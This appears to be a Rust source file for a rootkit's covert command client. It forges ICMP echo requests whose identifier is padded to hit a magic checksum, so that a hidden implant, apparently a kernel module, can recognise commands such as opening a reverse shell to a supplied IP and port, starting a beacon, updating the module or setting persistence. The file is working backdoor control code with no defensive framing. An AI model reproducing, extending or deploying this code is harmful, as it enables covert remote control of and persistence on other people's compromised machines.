use std::net::Ipv4Addr;
use std::time::Duration;

use icmp_socket::{Icmpv4Message, RawSocket4};

pub const TARGET_ICMP_CHECKSUM: u16 = 0x1929;
pub const SEQ_MAGIC: u16 = 0x1400;
pub const DEFAULT_PORT: u16 = 8081;

#[repr(u8)]
#[derive(Copy, Clone, Debug, PartialEq, Eq)]
pub enum ActionKind {
    RevShell = 0x01,
    BeaconStart = 0x02,
    UpdateLkm = 0x03,
    Persistence = 0x04,
    Test = 0x05,
}

impl ActionKind {
    pub const fn from_code(code: u8) -> Option<Self> {
        match code {
            0x01 => Some(Self::RevShell),
            0x02 => Some(Self::BeaconStart),
            0x03 => Some(Self::UpdateLkm),
            0x04 => Some(Self::Persistence),
            0x05 => Some(Self::Test),
            _ => None,
        }
    }

    pub const fn code(self) -> u8 {
        self as u8
    }
}

fn sum_words(data: &[u8]) -> u64 {
    let mut sum = 0u64;
    let mut i = 0;
    while i + 1 < data.len() {
        sum += ((data[i] as u64) << 8) | (data[i + 1] as u64);
        i += 2;
    }
    if i < data.len() {
        sum += (data[i] as u64) << 8;
    }
    sum
}

fn fold(mut sum: u64) -> u16 {
    while sum >> 16 != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    sum as u16
}

fn patch_word(sum: u64, target: u16) -> u16 {
    let modulus = 0xffffu64;
    let s = fold(sum) as u64;
    let desired = u64::from(!target);
    ((desired + modulus - (s % modulus)) % modulus) as u16
}

pub fn build_identifier(seq: u16, payload: &[u8], target: u16) -> u16 {
    let mut msg = Vec::with_capacity(8 + payload.len());
    msg.extend_from_slice(&[8, 0, 0, 0, 0, 0]);
    msg.extend_from_slice(&seq.to_be_bytes());
    msg.extend_from_slice(payload);
    patch_word(sum_words(&msg), target)
}

pub fn revshell_payload(ip: Ipv4Addr, port: u16) -> Vec<u8> {
    let mut data = ip.octets().to_vec();
    data.extend_from_slice(&port.to_be_bytes());
    data
}

pub fn send_trigger(dst: Ipv4Addr, action: ActionKind, payload: &[u8]) -> std::io::Result<()> {
    let seq = SEQ_MAGIC | action.code() as u16;
    let ident = build_identifier(seq, payload, TARGET_ICMP_CHECKSUM);

    let msg = Icmpv4Message::echo_request(ident, seq, payload.to_vec());
    let mut socket = RawSocket4::open()?;
    socket.set_read_timeout(Some(Duration::from_millis(500)))?;
    socket.send_to(dst, &msg)?;

    if let Ok((Icmpv4Message::EchoReply { identifier, sequence, .. }, from)) = socket.recv_from() {
        if identifier == ident && sequence == seq {
            println!("reply from {} id={:#x} seq={:#x}", from, identifier, sequence);
        }
    }
    Ok(())
}
